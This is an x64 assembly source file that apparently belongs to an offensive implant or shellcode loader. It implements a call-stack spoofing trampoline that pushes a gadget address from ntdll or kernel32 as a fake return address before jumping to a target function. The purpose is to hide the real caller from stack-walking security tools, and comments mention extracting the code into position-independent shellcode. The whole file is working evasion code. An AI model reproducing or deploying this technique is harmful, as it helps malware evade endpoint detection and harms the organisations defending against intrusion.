; Spoof.asm: Call-stack spoof trampoline (x64)
;
; ULONG_PTR SpoofCall(gadget, fn, a0, a1, a2, a3);
;
; Gadget MUST be: add rsp, 0x28; ret  (48 83 C4 28 C3) inside ntdll/kernel32
;
; Stack presented to fn:
;   [rsp+0x00] = gadget     ← spoofed return (legitimate module)
;   [rsp+0x08] = 0x28 bytes (matches gadget's add rsp,0x28)
;   [rsp+0x30] = real return into C caller
;
; fn RETs → gadget → add rsp,0x28; ret → back to C with RAX preserved.
; sub rsp,0x28 (not 0x20!) is required: 0x20 desyncs the ret and misaligns RSP.

bits 64
default rel

; Must be .text$B: Linker.ld / extract.py only keep .text$A/$B/$F
section .text$B
global SpoofCall

SpoofCall:
    mov     r10, rcx              ; gadget
    pop     r11                   ; real return address
    mov     rax, rdx              ; target
    mov     rcx, r8               ; a0
    mov     rdx, r9               ; a1
    mov     r8,  qword [rsp+20h]  ; a2
    mov     r9,  qword [rsp+28h]  ; a3
    push    r11                   ; real return
    sub     rsp, 28h              ; must match gadget (add rsp, 0x28)
    push    r10                   ; spoofed return
    jmp     rax
